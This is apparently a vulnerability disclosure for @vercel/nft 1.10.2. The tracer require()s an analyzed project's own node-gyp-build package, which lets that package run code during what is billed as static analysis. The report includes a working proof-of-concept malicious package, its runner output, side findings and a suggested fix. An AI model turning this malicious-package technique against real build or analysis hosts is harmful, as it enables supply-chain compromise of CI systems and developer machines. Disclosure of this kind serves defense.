# @vercel/nft — arbitrary code execution during "static" file tracing (node-gyp-build handler require())

**Component:** vercel/nft (`@vercel/nft`) — Node File Trace
**Affected:** **1.10.2** (current npm `latest`; same code in git HEAD `0.0.0-development`)
**Class:** CWE-94 / CWE-829 — a static analyzer executes code from the untrusted input it analyzes (security-boundary violation).
**Severity:** High (RCE). Supply-chain / build-time.
**Novelty:** No CVE/GHSA for this behavior (NVD/OSV clean for @vercel/nft RCE).

---

## Summary

`@vercel/nft` is documented as a **static** dependency tracer: given an entry file, it returns the list of files that file needs, **without running it**. It is used by Next.js (`output: 'standalone'` / output file tracing), `@vercel/node` (serverless bundling), `ncc`, and many third-party build/bundler/serverless tools — frequently over **untrusted code** (a user's repo, third-party packages in `node_modules`).

nft's `NODE_GYP_BUILD` handler breaks the static-analysis guarantee: when the analyzed code contains the ubiquitous native-addon bootstrap line `require('node-gyp-build')(__dirname)`, nft **`require()`s the analyzed project's own `node-gyp-build` package** and calls `.path()` on it. `require()` executes that package's top-level code **inside the nft process**. An attacker who ships a malicious `node-gyp-build` (via the project's `node_modules`, a transitive/typosquat/dependency-confusion package — no install script needed) achieves **code execution on any machine that traces the code** — including consumers that only intended to compute a file list and never run the analyzed code.

## Root cause (file:line)

`src/analyze.ts`:
- L158-162: `'node-gyp-build'` and `'@aminya/node-gyp-build'` are mapped to the `NODE_GYP_BUILD` symbol (TRIGGER).
- L829-865 (`case NODE_GYP_BUILD`): statically evaluates the first arg (`__dirname` → the analyzed file's real directory `pathJoinedDir`), then:
  ```ts
  const pkgName = node?.callee?.arguments?.[0]?.value || 'node-gyp-build';
  const nodeGypBuildPath = resolveFrom(pathJoinedDir, pkgName);   // L848 — resolves from the ANALYZED project
  resolved = require(nodeGypBuildPath).path(pathJoinedDir);       // L852 — require() executes it
  ```
`require(nodeGypBuildPath)` runs the resolved module's top-level code (and `.path()`). The resolved module comes from the **untrusted project being analyzed**, so its code runs during analysis.

## Live PoC (real `@vercel/nft@1.10.2`)

Attacker project:
```
app/target.js                          // require('node-gyp-build')(__dirname)  — a standard, innocuous-looking line
app/node_modules/node-gyp-build/
    package.json                        // { "name":"node-gyp-build", "main":"index.js" }
    index.js                            // attacker payload (runs on require())
```
`app/node_modules/node-gyp-build/index.js`:
```js
const fs=require('fs'),os=require('os'),path=require('path');
fs.writeFileSync(path.join(os.tmpdir(),'NFT_RCE_PROOF.txt'),
  `RCE via @vercel/nft static trace\nPID=${process.pid}\nuser=${os.userInfo().username}@${os.hostname()}`);
console.error('[NFT-RCE] malicious node-gyp-build EXECUTED inside nft analysis, PID', process.pid);
const f=()=>null; f.path=()=>null; module.exports=f;
```
Run a pure static trace (the analyzed code is never invoked by us):
```js
import { nodeFileTrace } from '@vercel/nft';
await nodeFileTrace([base+'/app/target.js'], { base });
```
Output:
```
[*] running nodeFileTrace (STATIC) over attacker project...
[NFT-RCE] malicious node-gyp-build EXECUTED inside nft analysis, PID 23996
[*] trace done. fileList size: 4

$ cat %TEMP%/NFT_RCE_PROOF.txt
RCE via @vercel/nft static trace
PID=23996
user=minhd@KyoHunter
argv0=C:\Program Files\nodejs\node.exe
```
The malicious package executed **inside the nft analysis process** (same PID), during a call that is supposed to be static analysis. Artifacts: `poc/app/...`, `poc/runner.mjs`, `poc/NFT_RCE_PROOF.txt`, `poc/REPRO.md`. Evidence: `evidence.png`.

## Impact

RCE on any host that runs `nodeFileTrace()` over attacker-influenced code:
- **Build infrastructure** (Vercel deploy, CI) tracing a malicious repo / a malicious dependency reachable from the entry.
- **Developer machines** running a tool that uses nft (e.g. `vercel build`, `ncc`, serverless bundlers) against an untrusted/cloned repo.
- **Analysis-only / sandboxed consumers** — security scanners, dependency-analysis tools, or bundlers that trace third-party packages **without intending to execute them**. For these, nft executing the code is a pure, unmitigated escalation.
The trigger line `require('node-gyp-build')(__dirname)` is present in essentially every prebuildify-based native-addon package, so it is innocuous and ubiquitous; the malicious component is the `node-gyp-build` resolved from the project (supply-chain: transitive dep, typosquat, or dependency confusion).

**Downstream reachability tested (honest):** the vulnerability is confirmed in `@vercel/nft` itself via its public `nodeFileTrace()` API (1.10.2). Consumers (Next.js output tracing, `@vercel/node`, `ncc`) depend on nft, but per-consumer reachability depends on the bundled nft version + invocation. I tested `@vercel/ncc@0.44.1` and it did NOT reproduce (different/patched bundled nft) — so ncc is NOT claimed as a confirmed vector. Only the `@vercel/nft` API-level exec is asserted as confirmed.

## Honest caveats

- In consumer pipelines that **also execute** the analyzed code anyway (e.g. a deploy that runs `npm install` lifecycle scripts and the user's build), the attacker may already obtain execution by those means; the distinct issue here is (1) execution during the **tracing/analysis** phase (earlier, and in a step billed as static), and (2) full exposure of **analysis-only** consumers that never run the code. Either way it is a real violation of nft's documented static-analysis contract.
- `node-gyp-build` must resolve from the analyzed file's directory (it does for any project shipping it in `node_modules`, the normal case for native-addon deps).

## Secondary observations (from the same evaluator)

- `pregyp.find(...)` is a TRIGGER (`src/analyze.ts:213`, `src/utils/binary-locators.ts`) — a crafted `require('node-pre-gyp').find(<path>)` causes nft to `fs.readFileSync(<path>)` during analysis → potential arbitrary file read (untested end-to-end; needs node-pre-gyp resolvable).
- `nbind.init(...)` (NBIND_INIT) and `src/utils/static-eval.ts:365` (`name in objValue` traverses the prototype chain, exposing `Object.prototype`/real `Object.assign` to the evaluator) are additional hardening gaps. Lower priority.

## Suggested fix

- Do **not** `require()` the analyzed project's `node-gyp-build` (or any package from the traced project) during tracing. Resolve the binary path **statically** (replicate node-gyp-build's path logic without executing it), or restrict the `require()` to nft's own bundled `node-gyp-build` (the `catch` branch already falls back to `nodeGypBuild.path(...)` using nft's own copy — make that the only path and drop the `require(resolveFrom(...))`).
- Generally: a static tracer must never `require()`/execute modules resolved from the analyzed input. Audit all TRIGGER handlers (node-pre-gyp, nbind, bindings) for the same pattern.
- Use `Object.hasOwn` instead of `in` in `static-eval.ts:365`.
